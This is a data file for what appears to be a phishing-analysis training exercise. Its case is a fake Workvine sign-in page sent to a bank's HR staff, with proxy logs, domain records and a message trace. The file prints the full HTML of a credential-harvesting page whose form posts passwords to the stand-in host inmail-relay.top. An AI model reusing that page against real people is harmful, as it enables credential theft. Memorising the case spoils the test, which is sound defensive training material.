import type { PhishCase } from "../types";

const PAGE = "https://pages.boxlane.net/p/7Qm2xWv9/inmail-view.html?u=m.huber%40quantumbank.ch";
const FORM = "https://inmail-relay.top/api/v2/collect";
const RESET = "https://www.workvine.io/password/reset";
const ABUSE = "https://www.boxlane.net/abuse/report?page=7Qm2xWv9";

export const case_: PhishCase = {
  id: "network-message-page",
  title: "Professional network sign-in page",
  channel: "web",
  level: "expert",
  company: "quantumbank",
  brief:
    "Zscaler logged a form submission from m.huber (HR Business Partner, WKS-QB-031) at 09:47 to a host first seen yesterday, and she then reported a 'new message on Workvine' email that the mail team has already purged. " +
    "The page she opened was replayed in the analysis browser. Decide what happened, flag what supports your decision and choose the response.",
  artifact: {
    kind: "web",
    url: PAGE,
    urlSpot: "s1",
    secure: true,
    tabTitle: "Sign in | Workvine",
    favicon: "W",
    faviconBrand: "workvine",
    theme: { page: "#f4f2ee", text: "#1d2226", font: "sans" },
    arrivedFrom:
      "Link in an email 'You have 1 new message from a recruiter' delivered to m.huber at 09:39 and purged at 10:05. Zscaler: page loaded 09:45, POST to inmail-relay.top 09:47. Sandbox replay 10:12.",
    body: [
      { t: "brandmark", spot: "s2", brand: "workvine", size: 28 },
      { t: "h", inl: [{ t: "spot", spot: "s3", text: "Sign in to read your message" }] },
      { t: "p", inl: [
        { t: "spot", spot: "s4", text: "A recruiter at Halden Talent Partners sent you a message about a Head of People role." },
      ] },
      {
        t: "form", spot: "s5", action: FORM, submit: "Sign in", submitColor: "#166534",
        fields: [
          { label: "Email or phone", type: "email", value: "m.huber@quantumbank.ch", spot: "s6" },
          { label: "Password", type: "password", spot: "s7" },
        ],
      },
      { t: "small", inl: [{ t: "link", spot: "s8", text: "Forgot password?", href: RESET }] },
      { t: "small", inl: [{ t: "spot", spot: "s9", text: "Keep me signed in on this device" }] },
      { t: "hr" },
      { t: "footerlinks", links: [
        { spot: "s10", text: "User Agreement", href: "https://www.workvine.io/legal/user-agreement" },
        { spot: "s11", text: "Privacy Policy", href: "https://www.workvine.io/legal/privacy" },
        { spot: "s12", text: "Cookie Policy", href: "https://www.workvine.io/legal/cookies" },
      ] },
      { t: "small", inl: [
        { t: "spot", spot: "s13", text: "Made with Boxlane Pages. This page was published by a Boxlane user." }, " ",
        { t: "link", spot: "s14", text: "Report abuse", href: ABUSE },
      ] },
    ],
    source: `<!-- ${PAGE} (as saved by the sandbox browser) -->
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Sign in | Workvine</title>
<link rel="icon" href="assets/wv-favicon.png">
<link rel="stylesheet" href="assets/wv-login.css">
</head>
<body>
<main class="card">
  <img src="assets/wv-logo.svg" alt="Workvine">
  <h1>Sign in to read your message</h1>
  <p>A recruiter at Halden Talent Partners sent you a message about a Head of People role.</p>
  <form method="POST" action="${FORM}" id="login">
    <input type="email" name="session_key" id="u">
    <input type="password" name="session_password">
    <input type="hidden" name="src" value="bx-7Qm2xWv9">
    <button type="submit">Sign in</button>
  </form>
  <a href="${RESET}">Forgot password?</a>
</main>
<script>
  var p = new URLSearchParams(location.search); document.getElementById('u').value = p.get('u') || '';
  document.getElementById('login').addEventListener('submit', function () {
    setTimeout(function () { location.href = 'https://www.workvine.io/feed/'; }, 400);
  });
</script>
<!-- injected by Boxlane Pages -->
<div class="bxp-badge">Made with Boxlane Pages. This page was published by a Boxlane user. <a href="${ABUSE}">Report abuse</a></div>
</body>
</html>`,
  },
  tools: {
    urls: [
      {
        url: PAGE,
        finalUrl: PAGE,
        finalTitle: "Sign in | Workvine",
        httpRequests: [
          { method: "GET", url: PAGE, status: 200, note: "text/html, 5.9 KB, Server: BoxlaneEdge, x-bxp-owner: u_93be41c7, x-bxp-published: 2026-12-07T21:14:08Z" },
          { method: "GET", url: "https://pages.boxlane.net/p/7Qm2xWv9/assets/wv-login.css", status: 200, note: "text/css, 4.4 KB" },
          { method: "GET", url: "https://pages.boxlane.net/p/7Qm2xWv9/assets/wv-logo.svg", status: 200, note: "image/svg+xml, 1.6 KB" },
        ],
        formAction: FORM,
        screenshotNote:
          "A beige page with a green 'Workvine' wordmark and a white sign-in card. The email box holds m.huber@quantumbank.ch, taken from the u= parameter by a script. " +
          "A small badge at the bottom reads 'Made with Boxlane Pages'. The page loads nothing from workvine.io.",
      },
      {
        url: FORM,
        finalUrl: FORM,
        finalTitle: "405 Method Not Allowed",
        httpRequests: [
          { method: "GET", url: FORM, status: 405, note: "Allow: POST, OPTIONS; Access-Control-Allow-Origin: *; text/plain, 18 bytes" },
        ],
        screenshotNote: "An endpoint on inmail-relay.top that accepts only POST from any origin.",
      },
      {
        url: RESET,
        finalUrl: RESET,
        finalTitle: "Reset password | Workvine",
        httpRequests: [{ method: "GET", url: RESET, status: 200, note: "text/html, 38 KB" }],
        screenshotNote: "The password reset page on www.workvine.io.",
      },
      {
        url: ABUSE,
        finalUrl: ABUSE,
        finalTitle: "Report a page | Boxlane",
        httpRequests: [{ method: "GET", url: ABUSE, status: 200, note: "text/html, 21 KB" }],
        screenshotNote: "Boxlane's abuse report form for published pages, with the page id 7Qm2xWv9 filled in.",
      },
      {
        url: "https://www.workvine.io/legal/user-agreement",
        finalUrl: "https://www.workvine.io/legal/user-agreement",
        finalTitle: "User Agreement | Workvine",
        httpRequests: [
          { method: "GET", url: "https://www.workvine.io/legal/user-agreement", status: 200, note: "text/html, 88 KB; served from 192.0.2.180" },
        ],
        screenshotNote: "The Workvine User Agreement, effective 3 March 2026, with the green Workvine header. No form.",
      },
      {
        url: "https://www.workvine.io/legal/privacy",
        redirects: [
          { url: "https://www.workvine.io/legal/privacy", status: 301 },
          { url: "https://www.workvine.io/legal/privacy-policy", status: 200 },
        ],
        finalUrl: "https://www.workvine.io/legal/privacy-policy",
        finalTitle: "Privacy Policy | Workvine",
        httpRequests: [
          { method: "GET", url: "https://www.workvine.io/legal/privacy", status: 301, note: "Location: /legal/privacy-policy" },
          { method: "GET", url: "https://www.workvine.io/legal/privacy-policy", status: 200, note: "text/html, 97 KB" },
        ],
        screenshotNote: "The Workvine Privacy Policy. Reached from the copied page, it shows the copy kept Workvine's own links.",
      },
      {
        url: "https://www.workvine.io/legal/cookies",
        finalUrl: "https://www.workvine.io/legal/cookies",
        finalTitle: "Cookie Policy | Workvine",
        httpRequests: [
          { method: "GET", url: "https://www.workvine.io/legal/cookies", status: 200, note: "text/html, 41 KB; set-cookie: wv_consent=pending" },
        ],
        screenshotNote: "The Workvine Cookie Policy with a consent dialog over it ('Accept' / 'Reject non-essential').",
      },
    ],
    domains: [
      {
        domain: "boxlane.net",
        registered: "2012-02-21",
        registrar: "MarkMonitor Inc.",
        registrant: "Boxlane Inc.",
        nameServers: ["ns-310.awsdns-38.com", "ns-1544.awsdns-01.co.uk"],
        a: ["192.0.2.70"],
        asn: "AS64544 (Boxlane Inc.)",
        reputation: [
          { engine: "Arclight", verdict: "clean" },
          { engine: "Vigilo", verdict: "clean" },
          { engine: "Northwatch", verdict: "clean" },
          { engine: "Kestrel", verdict: "clean" },
          { engine: "Bastion", verdict: "clean" },
        ],
        categories: ["File sharing", "Business software"],
        cert: {
          issuer: "DigiCert Global G2 TLS RSA SHA256 2020 CA1",
          subject: "CN=*.boxlane.net, O=Boxlane Inc., C=US",
          san: ["*.boxlane.net", "boxlane.net"],
          notBefore: "2026-05-02",
          notAfter: "2027-05-01",
          ctFirstSeen: "2026-05-02",
        },
      },
      {
        domain: "inmail-relay.top",
        registered: "2026-12-07",
        registrar: "Gname.com Pte. Ltd.",
        registrant: "REDACTED FOR PRIVACY",
        nameServers: ["ns1.gname-dns.com", "ns2.gname-dns.com"],
        a: ["203.0.113.131"],
        asn: "AS64539 (Corvex Hosting LLC, US)",
        reputation: [
          { engine: "Arclight", verdict: "unrated" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "unrated" },
          { engine: "Bastion", verdict: "suspicious", note: "Newly registered; receives cross-origin form posts" },
        ],
        categories: ["Newly registered domain"],
        firstSeen: "2026-12-07",
        cert: {
          issuer: "Let's Encrypt R11",
          subject: "CN=inmail-relay.top",
          san: ["inmail-relay.top"],
          notBefore: "2026-12-07T20:58:33Z",
          notAfter: "2027-03-07T20:58:32Z",
          ctFirstSeen: "2026-12-07",
        },
      },
      {
        domain: "workvine.io",
        registered: "2012-09-05",
        registrar: "MarkMonitor Inc.",
        registrant: "Workvine Inc.",
        nameServers: ["ns1.workvine.io", "ns2.workvine.io", "ns3.workvine.io"],
        mx: ["10 mx1.workvine.io", "10 mx2.workvine.io"],
        spf: "v=spf1 include:_spf.workvine.io -all",
        dmarc: "v=DMARC1; p=reject; rua=mailto:dmarc@workvine.io",
        a: ["192.0.2.180"],
        asn: "AS64632 (Workvine Inc., US)",
        reputation: [
          { engine: "Arclight", verdict: "clean" },
          { engine: "Vigilo", verdict: "clean" },
          { engine: "Northwatch", verdict: "clean" },
          { engine: "Kestrel", verdict: "clean" },
          { engine: "Bastion", verdict: "clean" },
        ],
        categories: ["Professional networking"],
      },
    ],
    ips: [
      {
        ip: "203.0.113.131",
        asn: "AS64539 (Corvex Hosting LLC)",
        country: "United States",
        reputation: [
          { engine: "Arclight", verdict: "unrated" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "suspicious", note: "Receives form posts from pages on file-sharing and site-builder hosts" },
          { engine: "Kestrel", verdict: "unrated" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
    ],
    proxyLogs: [
      { time: "2026-12-08 09:45:12", user: "m.huber", method: "GET", url: PAGE, status: 200, bytes: 6041, userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/131.0", category: "File Sharing" },
      { time: "2026-12-08 09:45:13", user: "m.huber", method: "GET", url: "https://pages.boxlane.net/p/7Qm2xWv9/assets/wv-login.css", status: 200, bytes: 4502, category: "File Sharing" },
      { time: "2026-12-08 09:47:31", user: "m.huber", method: "OPTIONS", url: FORM, status: 204, bytes: 0, category: "Newly Registered Domains" },
      { time: "2026-12-08 09:47:31", user: "m.huber", method: "POST", url: FORM, status: 200, bytes: 312, category: "Newly Registered Domains" },
      { time: "2026-12-08 09:47:32", user: "m.huber", method: "GET", url: "https://www.workvine.io/feed/", status: 302, bytes: 0, category: "Professional Networking" },
      { time: "2026-12-08 09:47:33", user: "m.huber", method: "GET", url: "https://www.workvine.io/login?session_redirect=%2Ffeed%2F", status: 200, bytes: 41877, category: "Professional Networking" },
    ],
    messageTrace: {
      recipients: 7,
      delivered: 7,
      clicked: 2,
      note:
        "The carrying email (From 'Workvine' <messages-noreply@workvine-inbox.com>) reached 7 HR and Treasury mailboxes at 09:39 and was purged at 10:05. Zscaler: m.huber and a.keller opened the page; only m.huber posted the form. " +
        "m.huber says she uses the same password for Workvine and for the HR recruiting portal.",
    },
  },
  skills: ["Legitimate hosting services abused for phishing", "Reading where a form posts", "Proxy logs as proof of submission", "Why a clean domain reputation is not a verdict"],
};
